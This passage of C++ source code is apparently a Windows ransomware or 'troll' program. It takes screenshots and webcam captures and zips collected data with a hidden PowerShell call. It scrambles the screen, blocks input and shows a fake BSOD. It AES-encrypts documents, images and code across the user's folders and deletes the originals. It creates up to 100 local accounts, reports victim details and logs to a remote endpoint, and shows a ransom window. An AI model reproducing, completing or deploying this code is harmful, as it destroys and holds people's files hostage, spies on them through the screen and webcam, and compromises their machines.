    g_report+="[SYS] uuid="+RunCmd(L"wmic csproduct get uuid /value")+"\n";
}

// ---------- screenshot / webcam ----------
static bool SaveDib(HDC src,HBITMAP bmp,int w,int h,const wstring& path){
    BITMAPINFO bi{};
    bi.bmiHeader.biSize=sizeof(BITMAPINFOHEADER);
    bi.bmiHeader.biWidth=w;
    bi.bmiHeader.biHeight=-h;
    bi.bmiHeader.biPlanes=1;
    bi.bmiHeader.biBitCount=32;
    bi.bmiHeader.biCompression=BI_RGB;
    DWORD sz=(DWORD)w*h*4;
    vector<BYTE> buf(sz);
    if(!GetDIBits(src,bmp,0,h,buf.data(),&bi,DIB_RGB_COLORS)) return false;
    BITMAPFILEHEADER fh{};
    fh.bfType=0x4D42;
    fh.bfOffBits=sizeof(fh)+sizeof(BITMAPINFOHEADER);
    fh.bfSize=fh.bfOffBits+sz;
    vector<BYTE> out;
    out.insert(out.end(),(BYTE*)&fh,(BYTE*)&fh+sizeof(fh));
    out.insert(out.end(),(BYTE*)&bi.bmiHeader,(BYTE*)&bi.bmiHeader+sizeof(BITMAPINFOHEADER));
    out.insert(out.end(),buf.begin(),buf.end());
    return WriteAll(path,out.data(),(DWORD)out.size());
}

static void Screenshot(const wstring& path){
    int W=GetSystemMetrics(SM_CXSCREEN), H=GetSystemMetrics(SM_CYSCREEN);
    HDC sc=GetDC(NULL);
    HDC mem=CreateCompatibleDC(sc);
    HBITMAP bmp=CreateCompatibleBitmap(sc,W,H);
    SelectObject(mem,bmp);
    BitBlt(mem,0,0,W,H,sc,0,0,SRCCOPY);
    bool ok=SaveDib(mem,bmp,W,H,path);
    DeleteObject(bmp); DeleteDC(mem); ReleaseDC(NULL,sc);
    Log("screenshot %s %dx%d",ok?"OK":"FAIL",W,H);
}

static void WebcamShot(const wstring& path){
    HWND hw=capCreateCaptureWindowW(L"cap",WS_POPUP,0,0,640,480,NULL,0);
    if(!hw){ Log("webcam FAIL window"); return; }
    if(!SendMessageW(hw,WM_CAP_DRIVER_CONNECT,0,0)){ Log("webcam FAIL connect"); DestroyWindow(hw); return; }
    SendMessageW(hw,WM_CAP_SET_PREVIEW,TRUE,0);
    Sleep(1600);
    SendMessageW(hw,WM_CAP_GRAB_FRAME,0,0);
    LRESULT r=SendMessageW(hw,WM_CAP_FILE_SAVEDIB,0,(LPARAM)path.c_str());
    SendMessageW(hw,WM_CAP_DRIVER_DISCONNECT,0,0);
    DestroyWindow(hw);
    Log("webcam %s",r?"OK":"FAIL save");
}

static bool MakeZip(const wstring& dir,const wstring& zip){
    DeleteFileW(zip.c_str());
    wchar_t t[MAX_PATH]={0}; GetTempPathW(MAX_PATH,t);
    wstring ps=wstring(t)+L"~z"+to_wstring(GetTickCount64())+L".ps1";
    string sc="Compress-Archive -Path '"+Narrow(dir)+"\\*' -DestinationPath '"
        +Narrow(zip)+"' -Force\r\n";
    WriteAll(ps,(BYTE*)sc.data(),(DWORD)sc.size());
    wstring cmd=L"powershell -NoProfile -ExecutionPolicy Bypass -File \""+ps+L"\"";
    STARTUPINFOW si{sizeof(si)}; PROCESS_INFORMATION pi{};
    if(CreateProcessW(NULL,(LPWSTR)cmd.c_str(),NULL,NULL,FALSE,CREATE_NO_WINDOW,NULL,NULL,&si,&pi)){
        WaitForSingleObject(pi.hProcess,40000);
        CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    }
    DeleteFileW(ps.c_str());
    bool ok=GetFileAttributesW(zip.c_str())!=INVALID_FILE_ATTRIBUTES;
    Log("zip %s",ok?"OK":"FAIL");
    return ok;
}

// ---------- melt ----------
static const COLORREF g_rain[24]={
    RGB(255,0,0),RGB(255,64,0),RGB(255,128,0),RGB(255,192,0),
    RGB(255,255,0),RGB(192,255,0),RGB(128,255,0),RGB(64,255,0),
    RGB(0,255,0),RGB(0,255,64),RGB(0,255,128),RGB(0,255,192),
    RGB(0,255,255),RGB(0,192,255),RGB(0,128,255),RGB(0,64,255),
    RGB(0,0,255),RGB(64,0,255),RGB(128,0,255),RGB(192,0,255),
    RGB(255,0,255),RGB(255,0,192),RGB(255,0,128),RGB(255,0,64)
};

static const wchar_t* g_pops[]={
    L"trolled :)",L"your files are gone",L"MEMZ was here",
    L"stop clicking",L"no escape",L"did you back up?",
    L"nice desktop",L"this is fine",L"almost done"
};

static bool Running(){
    if(g_meltStop) return false;
    if(GetTickCount64()-g_meltStart<MIN_MELT) return true;
    return !g_encDone;
}

static DWORD WINAPI PopThread(LPVOID){
    while(Running()){
        Sleep(1100);
        if(!Running()) break;
        MessageBoxW(NULL,g_pops[rand()%9],L"troll.exe",MB_OK|MB_ICONWARNING|MB_TOPMOST);
    }
    return 0;
}

static DWORD WINAPI AudioThread(LPVOID){
    const wchar_t* wavs[]={L"SystemHand",L"SystemQuestion",L"SystemExclamation",L"SystemAsterisk"};
    while(Running()){
        Beep(200+rand()%2400,60+rand()%140);
        if(rand()%8==0) PlaySoundW(wavs[rand()%4],NULL,SND_ALIAS|SND_ASYNC);
        Sleep(30);
    }
    PlaySoundW(NULL,NULL,0);
    return 0;
}

static DWORD WINAPI MeltThread(LPVOID){
    HDC sc=GetDC(NULL);
    int W=GetSystemMetrics(SM_CXSCREEN), H=GetSystemMetrics(SM_CYSCREEN);
    HDC mem=CreateCompatibleDC(sc);
    HBITMAP bmp=CreateCompatibleBitmap(sc,W,H);
    SelectObject(mem,bmp);
    BitBlt(mem,0,0,W,H,sc,0,0,SRCCOPY);
    const DWORD rops[]={SRCCOPY,SRCINVERT,SRCAND,SRCPAINT,NOTSRCCOPY,BLACKNESS,WHITENESS};
    ULONGLONG start=GetTickCount64();
    int tick=0;
    bool blocked=false;
    while(Running()){
        int bw=40+rand()%260, bh=6+rand()%110;
        int sx=rand()%(W-bw>0?W-bw:1), sy=rand()%(H-bh>0?H-bh:1);
        int dx=rand()%(W-bw>0?W-bw:1), dy=rand()%(H-bh>0?H-bh:1);
        BitBlt(sc,dx,dy,bw,bh,mem,sx,sy,rops[rand()%7]);
        if(rand()%3==0){
            int by=rand()%H;
            HBRUSH br=CreateSolidBrush(g_rain[rand()%24]);
            RECT rr{rand()%W,by,W,by+4+rand()%26};
            FillRect(sc,&rr,br);
            DeleteObject(br);
        }
        if(rand()%10==0){
            int sy2=rand()%H, hh=8+rand()%40;
            BitBlt(sc,rand()%40-20,sy2,W,hh,sc,0,sy2,SRCCOPY);
        }
        if(rand()%5==0){
            wchar_t t[64];
            wsprintfW(t,L"0x%08X",rand()*rand());
            SetBkMode(sc,TRANSPARENT);
            SetTextColor(sc,g_rain[rand()%24]);
            TextOutW(sc,rand()%W,rand()%H,t,lstrlenW(t));
        }
        if(rand()%6==0) SetCursorPos(rand()%W,rand()%H);
        if(++tick%200==0){
            BitBlt(mem,0,0,W,H,sc,0,0,SRCCOPY);
            if(rand()%2) BitBlt(sc,0,0,W,H,sc,0,0,NOTSRCCOPY);
        }
        if(!blocked&&GetTickCount64()-start>HARD_CAP-8000){ BlockInput(TRUE); blocked=true; }
        Sleep(5);
    }
    if(blocked) BlockInput(FALSE);
    DeleteObject(bmp); DeleteDC(mem); ReleaseDC(NULL,sc);
    return 0;
}

static void Bsod(int ms){
    Log("showing BSOD");
    int W=GetSystemMetrics(SM_CXSCREEN), H=GetSystemMetrics(SM_CYSCREEN);
    HDC sc=GetDC(NULL);
    HBRUSH b=CreateSolidBrush(RGB(0,90,158));
    RECT r{0,0,W,H};
    FillRect(sc,&r,b);
    DeleteObject(b);
    HFONT f1=CreateFontW(110,0,0,0,FW_NORMAL,0,0,0,0,0,0,0,0,L"Segoe UI");
    HFONT f2=CreateFontW(26,0,0,0,FW_NORMAL,0,0,0,0,0,0,0,0,L"Segoe UI");
    HGDIOBJ old=SelectObject(sc,f1);
    SetBkMode(sc,TRANSPARENT);
    SetTextColor(sc,RGB(255,255,255));
    TextOutW(sc,W/2-60,H/2-140,L":(",3);
    SelectObject(sc,f2);
    TextOutW(sc,W/2-260,H/2,L"Your PC ran into a problem and needs to restart.",47);
    TextOutW(sc,W/2-260,H/2+40,L"We're just collecting some error info, and then we'll",52);
    TextOutW(sc,W/2-260,H/2+80,L"encrypt your files for you.",27);
    Sleep(ms);
    SelectObject(sc,old);
    DeleteObject(f1); DeleteObject(f2);
    ReleaseDC(NULL,sc);
}

// ---------- encryption ----------
static const wchar_t* g_ext[]={
    L".txt",L".doc",L".docx",L".xls",L".xlsx",L".ppt",L".pptx",L".pdf",
    L".jpg",L".jpeg",L".png",L".gif",L".bmp",L".mp3",L".mp4",L".mkv",
    L".zip",L".rar",L".7z",L".psd",L".ai",L".svg",L".csv",L".json",
    L".cpp",L".h",L".cs",L".py",L".js",L".html",L".css",L".sql",
    L".db",L".dat",L".iso",L".ps1",L".vbs",L".bat",L".md",L".rtf"
};

static bool OkExt(const wstring& p){
    size_t d=p.find_last_of(L'.');
    if(d==wstring::npos) return false;
    wstring e=p.substr(d);
    for(wchar_t& c: e) c=(wchar_t)towlower(c);
    for(auto x: g_ext) if(e==x) return true;
    return false;
}

static bool SkipDir(const wstring& n){
    return n==L"AppData"||n==L"node_modules"||n==L".git"||n==L"$RECYCLE.BIN"
        ||n==L"Windows"||n==L"Program Files"||n==L"Program Files (x86)";
}

static void EncOne(const wstring& p){
    vector<BYTE> in;
    if(!ReadAll(p,in)){ Log("enc R %s",Narrow(p).c_str()); return; }
    if(in.size()<8) return;
    BYTE iv[16]; Rb(iv,16);
    vector<BYTE> ct;
    if(!AesCbc(g_key,iv,in.data(),(DWORD)in.size(),true,ct)){ Log("enc E %s",Narrow(p).c_str()); return; }
    vector<BYTE> o;
    o.insert(o.end(),iv,iv+16);
    o.insert(o.end(),ct.begin(),ct.end());
    wstring tgt=p+EXT;
    if(!WriteAll(tgt,o.data(),(DWORD)o.size())){ Log("enc W %s",Narrow(p).c_str()); return; }
    SetFileAttributesW(p.c_str(),FILE_ATTRIBUTE_NORMAL);
    if(!DeleteFileW(p.c_str())) Log("enc D %s",Narrow(p).c_str());
    InterlockedIncrement(&g_count);
}

static void EncWalk(const wstring& dir){
    WIN32_FIND_DATAW fd;
    HANDLE h=FindFirstFileExW((dir+L"\\*").c_str(),FindExInfoBasic,&fd,
        FindExSearchNameMatch,NULL,0);
    if(h==INVALID_HANDLE_VALUE){ Log("enc F %s",Narrow(dir).c_str()); return; }
    do{
        wstring full=dir+L"\\"+fd.cFileName;
        if(fd.dwFileAttributes&FILE_ATTRIBUTE_DIRECTORY){
            if(fd.cFileName[0]==L'.') continue;
            if(fd.dwFileAttributes&FILE_ATTRIBUTE_REPARSE_POINT) continue;
            if(SkipDir(fd.cFileName)) continue;
            EncWalk(full);
            continue;
        }
        if(fd.dwFileAttributes&FILE_ATTRIBUTE_REPARSE_POINT) continue;
        if(fd.nFileSizeHigh||fd.nFileSizeLow>MAX_FILE) continue;
        if(!OkExt(full)) continue;
        if(full.size()>250) continue;
        EncOne(full);
    }while(FindNextFileW(h,&fd));
    FindClose(h);
}

static int DecWalk(const wstring& dir){
    int ok=0;
    WIN32_FIND_DATAW fd;
    HANDLE h=FindFirstFileExW((dir+L"\\*").c_str(),FindExInfoBasic,&fd,
        FindExSearchNameMatch,NULL,0);
    if(h==INVALID_HANDLE_VALUE){ Log("dec F %s",Narrow(dir).c_str()); return 0; }
    do{
        wstring full=dir+L"\\"+fd.cFileName;
        if(fd.dwFileAttributes&FILE_ATTRIBUTE_DIRECTORY){
            if(fd.cFileName[0]==L'.') continue;
            if(fd.dwFileAttributes&FILE_ATTRIBUTE_REPARSE_POINT) continue;
            if(SkipDir(fd.cFileName)) continue;
            ok+=DecWalk(full);
            continue;
        }
        size_t d=full.find_last_of(L'.');
        if(d==wstring::npos||full.substr(d)!=EXT) continue;
        vector<BYTE> in;
        if(!ReadAll(full,in)){ Log("dec R %s",Narrow(full).c_str()); continue; }
        if(in.size()<17){ Log("dec short %s",Narrow(full).c_str()); continue; }
        BYTE iv[16]; memcpy(iv,in.data(),16);
        vector<BYTE> pt;
        if(!AesCbc(g_key,iv,in.data()+16,(DWORD)in.size()-16,false,pt)){
            Log("dec E %s",Narrow(full).c_str()); continue;
        }
        if(WriteAll(full.substr(0,d),pt.data(),(DWORD)pt.size())){
            SetFileAttributesW(full.c_str(),FILE_ATTRIBUTE_NORMAL);
            DeleteFileW(full.c_str());
            ok++;
        } else Log("dec W %s",Narrow(full).c_str());
    }while(FindNextFileW(h,&fd));
    FindClose(h);
    return ok;
}

static DWORD WINAPI EncThread(LPVOID){
    wchar_t up[MAX_PATH]={0};
    SHGetFolderPathW(NULL,CSIDL_PROFILE,0,0,up);
    Log("enc start %s",Narrow(up).c_str());
    if(up[0]) EncWalk(wstring(up));
    else Log("enc: profile path EMPTY");
    const int ids[]={CSIDL_DESKTOPDIRECTORY,CSIDL_PERSONAL,CSIDL_MYPICTURES,
                     CSIDL_MYMUSIC,CSIDL_MYVIDEO,0x003C};
    for(int id: ids){
        wchar_t d[MAX_PATH]={0};
        if(SUCCEEDED(SHGetFolderPathW(NULL,id,0,0,d))) EncWalk(wstring(d));
    }
    Log("enc done: %ld files",(long)g_count);
    g_encDone=true;
    return 0;
}

// ---------- theme ----------
static void MakeRedBmp(const wstring& p){
    int w=32,h=32;
    BITMAPINFO bi{};
    bi.bmiHeader.biSize=sizeof(BITMAPINFOHEADER);
    bi.bmiHeader.biWidth=w;
    bi.bmiHeader.biHeight=-h;
    bi.bmiHeader.biPlanes=1;
    bi.bmiHeader.biBitCount=32;
    vector<BYTE> buf(w*h*4);
    for(int i=0;i<w*h;i++){ buf[i*4]=20; buf[i*4+1]=20; buf[i*4+2]=110; buf[i*4+3]=255; }
    BITMAPFILEHEADER fh{};
    fh.bfType=0x4D42;
    fh.bfOffBits=sizeof(fh)+sizeof(BITMAPINFOHEADER);
    fh.bfSize=fh.bfOffBits+(DWORD)buf.size();
    vector<BYTE> o;
    o.insert(o.end(),(BYTE*)&fh,(BYTE*)&fh+sizeof(fh));
    o.insert(o.end(),(BYTE*)&bi.bmiHeader,(BYTE*)&bi.bmiHeader+sizeof(BITMAPINFOHEADER));
    o.insert(o.end(),buf.begin(),buf.end());
    WriteAll(p,o.data(),(DWORD)o.size());
}

static void ThemeRed(){
    HKEY k;
    if(!RegOpenKeyExW(HKEY_CURRENT_USER,
        L"Software\\Microsoft\\Windows\\CurrentVersion\\Themes\\Personalize",0,KEY_SET_VALUE,&k)){
        DWORD z=0;
        RegSetValueExW(k,L"AppsUseLightTheme",0,REG_DWORD,(BYTE*)&z,4);
        RegSetValueExW(k,L"SystemUsesLightTheme",0,REG_DWORD,(BYTE*)&z,4);
        RegCloseKey(k);
    }
    if(!RegOpenKeyExW(HKEY_CURRENT_USER,L"Software\\Microsoft\\Windows\\DWM",0,KEY_SET_VALUE,&k)){
        DWORD c=0xC4000000, a=0x000000FF, e=1;
        RegSetValueExW(k,L"ColorizationColor",0,REG_DWORD,(BYTE*)&c,4);
        RegSetValueExW(k,L"AccentColor",0,REG_DWORD,(BYTE*)&a,4);
        RegSetValueExW(k,L"ColorPrevalence",0,REG_DWORD,(BYTE*)&e,4);
        RegCloseKey(k);
    }
    if(!RegOpenKeyExW(HKEY_CURRENT_USER,L"Control Panel\\Colors",0,KEY_SET_VALUE,&k)){
        wchar_t v[]=L"90 0 0";
        RegSetValueExW(k,L"Background",0,REG_SZ,(BYTE*)v,sizeof(v));
        RegCloseKey(k);
    }
    wstring wp=g_dir+L"\\red.bmp";
    MakeRedBmp(wp);
    SystemParametersInfoW(SPI_SETDESKWALLPAPER,0,(PVOID)wp.c_str(),
        SPIF_UPDATEINIFILE|SPIF_SENDCHANGE);
    Log("theme set to red");
}

static void ThemeReset(){
    HKEY k;
    if(!RegOpenKeyExW(HKEY_CURRENT_USER,L"Control Panel\\Colors",0,KEY_SET_VALUE,&k)){
        wchar_t v[]=L"0 0 0";
        RegSetValueExW(k,L"Background",0,REG_SZ,(BYTE*)v,sizeof(v));
        RegCloseKey(k);
    }
    if(!RegOpenKeyExW(HKEY_CURRENT_USER,L"Software\\Microsoft\\Windows\\DWM",0,KEY_SET_VALUE,&k)){
        DWORD c=0xC4000000;
        RegSetValueExW(k,L"ColorizationColor",0,REG_DWORD,(BYTE*)&c,4);
        RegCloseKey(k);
    }
    SystemParametersInfoW(SPI_SETDESKWALLPAPER,0,(PVOID)L"",
        SPIF_UPDATEINIFILE|SPIF_SENDCHANGE);
}

// ---------- 100 fake Windows accounts ----------
static const wchar_t* g_sym[]={
    L"Ø",L"Æ",L"†",L"§",L"ÿ",L"ë",L"ø",L"£",L"Þ",L"ç",
    L"ü",L"ï",L"Å",L"ñ",L"ß",L"ð",L"µ",L"¶",L"×",L"Ð"
};
static const wchar_t* g_word[]={
    L"mega",L"ther",L"end",L"stem",L"void",L"lost",
    L"cho",L"crypt",L"escape",L"plz",L"ruin",L"calypse"
};

static NET_API_STATUS TryAdd(const wstring& u,const wchar_t* pw,DWORD* parmOut){
    USER_INFO_3 ui{};
    ui.usri3_name=(LPWSTR)u.c_str();
    ui.usri3_password=(LPWSTR)pw;
    ui.usri3_priv=USER_PRIV_USER;
    ui.usri3_flags=UF_SCRIPT|UF_DONT_EXPIRE_PASSWD;
    DWORD p=0;
    NET_API_STATUS r=NetUserAdd(NULL,3,(LPBYTE)&ui,&p);
    if(parmOut) *parmOut=p;
    if(r!=NERR_Success) return r;
    LOCALGROUP_MEMBERS_INFO_3 m{};
    m.lgrmi3_domainandname=(LPWSTR)u.c_str();
    NetLocalGroupAddMembers(NULL,L"Users",3,(LPBYTE)&m,1);
    return NERR_Success;
}

static wstring Sanitize(const wstring& in){
    wstring o;
    for(wchar_t c: in){
        if((c>=L'a'&&c<=L'z')||(c>=L'A'&&c<=L'Z')||(c>=L'0'&&c<=L'9')||c==L'_'||c==L'-')
            o+=c;
    }
    if(o.empty()) o=L"NoEsc";
    if(o.size()>20) o=o.substr(0,20);
    return o;
}

static NET_API_STATUS AddOne(const wstring& u,int idx){
    const wchar_t* pwds[]={PASS,L"1234",L"Passw0rd!"};
    NET_API_STATUS last=0;
    DWORD parm=0;

    for(auto pw: pwds){
        NET_API_STATUS r=TryAdd(u,pw,&parm);
        if(r==NERR_Success) return NERR_Success;
        last=r;
        Log("profile %s attempt code=%lu parm=%lu",Narrow(u).c_str(),
            (unsigned long)r,(unsigned long)parm);
        if(r==ERROR_ACCESS_DENIED) return r;
    }

    wstring alt=Sanitize(u);
    if(alt!=u){
        NET_API_STATUS r=TryAdd(alt,PASS,&parm);
        if(r==NERR_Success){
            Log("profile %s ascii fallback %s OK",Narrow(u).c_str(),Narrow(alt).c_str());
            return NERR_Success;
        }
    }

    wstring alt2=L"NoEsc_"+to_wstring(idx);
    if(TryAdd(alt2,PASS,&parm)==NERR_Success){
        Log("profile %s index fallback %s OK",Narrow(u).c_str(),Narrow(alt2).c_str());
        return NERR_Success;
    }
    return last;
}

static void MakeUsers(){
    set<wstring> seen;
    int n=0, guard=0, fail=0;
    Log("profiles: start (elevated=%d) password=%ls",(int)IsElevated(),PASS);
    Post("creating Windows accounts, password "+Narrow(PASS)
        +", elevated="+string(IsElevated()?"yes":"no"));
    while(n<100&&guard<5000){
        guard++;
        wstring u=g_sym[rand()%20];
        u+=g_word[rand()%12];
        u+=L"_";
        u+=g_sym[rand()%20];
        if(rand()%2) u+=to_wstring(rand()%1000);
        if(u.size()>20) u=u.substr(0,20);
        if(!seen.insert(u).second) continue;

        NET_API_STATUS r=AddOne(u,n);
        if(r!=NERR_Success){
            fail++;
            Log("profile FAIL %s code=%lu",Narrow(u).c_str(),(unsigned long)r);
            continue;
        }
        g_made.push_back(u);
        n++;
        Log("profile created %s (%d/100)",Narrow(u).c_str(),n);
        if(n%10==0) Post("profiles created: "+to_string(n)+"/100, failed: "+to_string(fail));
    }
    Log("profiles: done, %d created, %d failed",n,fail);
    Post("profiles done. created="+to_string(n)+" failed="+to_string(fail));
}

static DWORD WINAPI UserThread(LPVOID){ MakeUsers(); return 0; }

static void KillUsers(){
    int ok=0,fail=0;
    for(auto& u: g_made){
        if(NetUserDel(NULL,u.c_str())==NERR_Success) ok++;
        else { fail++; Log("userdel FAIL %s",Narrow(u).c_str()); }
    }
    Log("profiles removed: %d ok, %d fail",ok,fail);
    g_made.clear();
}

// ---------- progress ----------
static void Progress(const wchar_t* msg){
    HDC sc=GetDC(NULL);
    int W=GetSystemMetrics(SM_CXSCREEN), H=GetSystemMetrics(SM_CYSCREEN);
    HBRUSH b=CreateSolidBrush(RGB(8,8,12));
    RECT r{0,0,W,H};
    FillRect(sc,&r,b);
    DeleteObject(b);
    HFONT f=CreateFontW(30,0,0,0,FW_NORMAL,0,0,0,0,0,0,0,0,L"Consolas");
    HGDIOBJ o=SelectObject(sc,f);
    SetBkMode(sc,TRANSPARENT);
    SetTextColor(sc,RGB(0,255,120));
    TextOutW(sc,60,H/2-20,msg,lstrlenW(msg));
    SelectObject(sc,o);
    DeleteObject(f);
    ReleaseDC(NULL,sc);
}

// ---------- key verification ----------
static string MakeVerify(){
    const char* probe="NoEscOK";
    BYTE iv[16]; Rb(iv,16);
    vector<BYTE> ct;
    if(!AesCbc(g_key,iv,(BYTE*)probe,8,true,ct)) return "";
    vector<BYTE> o;
    o.insert(o.end(),iv,iv+16);
    o.insert(o.end(),ct.begin(),ct.end());
    return B64Enc(o.data(),(DWORD)o.size());
}

static bool CheckVerify(const string& b64){
    vector<BYTE> raw;
    if(!B64Dec(b64,raw)||raw.size()<33) return false;
    BYTE iv[16]; memcpy(iv,raw.data(),16);
    vector<BYTE> pt;
    if(!AesCbc(g_key,iv,raw.data()+16,(DWORD)raw.size()-16,false,pt)) return false;
    return pt.size()==8&&memcmp(pt.data(),"NoEscOK",8)==0;
}

// ---------- state ----------
static void SaveState(){
    string s=g_keyHex+"\n"+to_string(g_count)+"\n"+MakeVerify()+"\n";
    for(auto& u: g_made) s+=Narrow(u)+"\n";
    WriteAll(g_state,(BYTE*)s.data(),(DWORD)s.size());
    Log("state saved (%d profiles)",(int)g_made.size());
}

static bool LoadState(){
    vector<BYTE> b;
    if(!ReadAll(g_state,b)){ Log("state MISSING"); return false; }
    string s((char*)b.data(),b.size());
    size_t p1=s.find('\n');
    if(p1==string::npos) return false;
    size_t p2=s.find('\n',p1+1);
    if(p2==string::npos) return false;
    size_t p3=s.find('\n',p2+1);
    if(p3==string::npos) return false;
    g_keyHex=s.substr(0,p1);
    g_count=(LONG)atol(s.c_str()+p1+1);
    string verify=s.substr(p2+1,p3-p2-1);
    size_t i=p3+1;
    while(i<s.size()){
        size_t e=s.find('\n',i);
        if(e==string::npos) e=s.size();
        if(e>i){
            string w=s.substr(i,e-i);
            g_made.push_back(wstring(w.begin(),w.end()));
        }
        i=e+1;
    }
    BYTE hh[32];
    if(g_keyHex.empty()) return false;
    if(!Sha256((BYTE*)g_keyHex.data(),(DWORD)g_keyHex.size(),hh)) return false;
    memcpy(g_key,hh,32);
    Log("state loaded, key=%s profiles=%d",g_keyHex.c_str(),(int)g_made.size());
    if(!verify.empty()){
        if(CheckVerify(verify)) Log("key verification PASSED");
        else Log("key verification FAILED - wrong key in state");
    }
    return true;
}

// ---------- manual key entry ----------
static HWND g_akeyEdit=NULL;
static bool g_akeyDone=false;

static LRESULT CALLBACK AKeyEditProc(HWND h,UINT m,WPARAM w,LPARAM l){
    if(m==WM_CHAR&&w==VK_RETURN){ g_akeyDone=true; return 0; }
    return CallWindowProcW((WNDPROC)GetWindowLongPtrW(h,GWLP_USERDATA),h,m,w,l);
}

static LRESULT CALLBACK AKeyProc(HWND h,UINT m,WPARAM w,LPARAM l){
    switch(m){
    case WM_CREATE:{
        CreateWindowW(L"STATIC",L"Enter the key:",WS_CHILD|WS_VISIBLE,20,20,360,24,h,NULL,NULL,NULL);
        g_akeyEdit=CreateWindowW(L"EDIT",L"",WS_CHILD|WS_VISIBLE|WS_BORDER|ES_CENTER,
            20,52,360,30,h,NULL,NULL,NULL);
        SetWindowLongPtrW(g_akeyEdit,GWLP_USERDATA,
            (LONG_PTR)SetWindowLongPtrW(g_akeyEdit,GWLP_WNDPROC,(LONG_PTR)AKeyEditProc));
        CreateWindowW(L"BUTTON",L"OK",WS_CHILD|WS_VISIBLE|BS_PUSHBUTTON,
            160,98,80,30,h,(HMENU)2,NULL,NULL);
        SetFocus(g_akeyEdit);
        return 0;
    }
    case WM_COMMAND:
        if(LOWORD(w)==2){ g_akeyDone=true; return 0; }
        return 0;
    case WM_CLOSE: g_akeyDone=true; return 0;
    }
    return DefWindowProcW(h,m,w,l);
}

static bool AskKey(wstring& out){
    WNDCLASSEXW wc{sizeof(wc)};
    wc.lpfnWndProc=AKeyProc;
    wc.hInstance=GetModuleHandleW(NULL);
    wc.hCursor=LoadCursor(NULL,IDC_ARROW);
    wc.hbrBackground=(HBRUSH)(COLOR_BTNFACE+1);
    wc.lpszClassName=L"NoEscAsk";
    RegisterClassExW(&wc);
    HWND h=CreateWindowExW(WS_EX_TOPMOST,wc.lpszClassName,L"decrypt",
        WS_OVERLAPPED|WS_CAPTION|WS_SYSMENU|WS_VISIBLE,420,320,410,175,
        NULL,NULL,wc.hInstance,NULL);
    ShowWindow(h,SW_SHOW);
    MSG msg;
    while(!g_akeyDone&&GetMessageW(&msg,NULL,0,0)){
        TranslateMessage(&msg); DispatchMessageW(&msg);
    }
    wchar_t b[128]={0};
    GetWindowTextW(g_akeyEdit,b,127);
    out=b;
    DestroyWindow(h);
    return !out.empty();
}

// ---------- ransom ----------
static HWND g_edit=NULL, g_win=NULL;
static bool g_busy=false;

static void Finish(){
    BlockInput(FALSE);
    Log("decrypt start");

    wchar_t up[MAX_PATH]={0};
    SHGetFolderPathW(NULL,CSIDL_PROFILE,0,0,up);
    int ok=DecWalk(wstring(up));
    const int ids[]={CSIDL_DESKTOPDIRECTORY,CSIDL_PERSONAL,CSIDL_MYPICTURES,
                     CSIDL_MYMUSIC,CSIDL_MYVIDEO,0x003C};
    for(int id: ids){
        wchar_t d[MAX_PATH]={0};
        if(SUCCEEDED(SHGetFolderPathW(NULL,id,0,0,d))) ok+=DecWalk(wstring(d));
    }
    Log("decrypt done, %d files restored",ok);

    if(ok>0){
        KillUsers();
        ThemeReset();
        DeleteFileW((g_dir+L"\\message.txt").c_str());
        DeleteFileW(g_startup.c_str());
        DeleteFileW((g_docs+L"\\decrypt.exe").c_str());
        DeleteFileW((g_docs+L"\\READ_ME.txt").c_str());
        DeleteFileW(g_state.c_str());
        HKEY k;
        if(!RegOpenKeyExW(HKEY_CURRENT_USER,
            L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",0,KEY_SET_VALUE,&k)){
            RegDeleteValueW(k,L"NoEsc");
            RegCloseKey(k);
        }
        RunCmd(L"schtasks /delete /tn \"NoEscStage2\" /f");
        Post("! victim restored\npc name: "+g_pc+"\nfiles: "+to_string(ok)
            +"\n\n```\n"+g_log.substr(g_log.size()>1200?g_log.size()-1200:0)+"\n```");
        wstring m=L"Your files have been decrypted.\n\n"+to_wstring(ok)+L" files restored.";
        MessageBoxW(NULL,m.c_str(),L"troll.exe",MB_OK|MB_ICONINFORMATION);
        ShowWindow(g_taskbar,SW_SHOW);
        ExitProcess(0);
    }

    Post("! decrypt FAILED\npc name: "+g_pc+"\n\n```\n"
        +g_log.substr(g_log.size()>1200?g_log.size()-1200:0)+"\n```");
    MessageBoxW(NULL,
        L"Nothing was decrypted.\n\n"
        L"The key does not match the encrypted files, or no encrypted files were found.\n"
        L"Check the log in %TEMP%\\~ns_enc.log",
        L"troll.exe",MB_OK|MB_ICONERROR);
    ShowWindow(g_taskbar,SW_SHOW);
    ExitProcess(1);
}

static void TryUnlock(){
    if(g_busy) return;
    wchar_t buf[128]={0};
    GetWindowTextW(g_edit,buf,127);
    string t;
    for(wchar_t c: wstring(buf)) t+=(char)towlower(c);
    if(t!=g_keyHex){
        SetWindowTextW(g_edit,L"");
        for(int i=0;i<3;i++){
            RECT r; GetWindowRect(g_win,&r);
            SetWindowPos(g_win,NULL,r.left+12,r.top,0,0,SWP_NOSIZE|SWP_NOZORDER); Sleep(35);
            SetWindowPos(g_win,NULL,r.left-12,r.top,0,0,SWP_NOSIZE|SWP_NOZORDER); Sleep(35);
            SetWindowPos(g_win,NULL,r.left,r.top,0,0,SWP_NOSIZE|SWP_NOZORDER); Sleep(35);
        }
        return;
    }
    g_busy=true;
    Finish();
}

static LRESULT CALLBACK EditProc(HWND h,UINT m,WPARAM w,LPARAM l){
    if(m==WM_CHAR&&w==VK_RETURN){ TryUnlock(); return 0; }
    return CallWindowProcW((WNDPROC)GetWindowLongPtrW(h,GWLP_USERDATA),h,m,w,l);
}

static LRESULT CALLBACK RansomProc(HWND h,UINT m,WPARAM w,LPARAM l){
    switch(m){
    case WM_CREATE:{
        g_win=h;
        RECT cr; GetClientRect(h,&cr);
        int W=cr.right;
        HFONT big=CreateFontW(30,0,0,0,FW_BOLD,0,0,0,0,0,0,0,0,L"Consolas");
        HFONT mid=CreateFontW(18,0,0,0,FW_NORMAL,0,0,0,0,0,0,0,0,L"Consolas");
        HFONT inp=CreateFontW(22,0,0,0,FW_NORMAL,0,0,0,0,0,0,0,0,L"Consolas");
        HWND t1=CreateWindowW(L"STATIC",L"YOUR FILES HAVE BEEN ENCRYPTED",
            WS_CHILD|WS_VISIBLE|SS_CENTER,0,30,W,40,h,NULL,NULL,NULL);
        SendMessageW(t1,WM_SETFONT,(WPARAM)big,TRUE);
        wchar_t sub[128];
        wsprintfW(sub,L"%ld files. no escape.",(long)g_count);
        HWND t2=CreateWindowW(L"STATIC",sub,WS_CHILD|WS_VISIBLE|SS_CENTER,0,80,W,30,h,NULL,NULL,NULL);
        SendMessageW(t2,WM_SETFONT,(WPARAM)mid,TRUE);
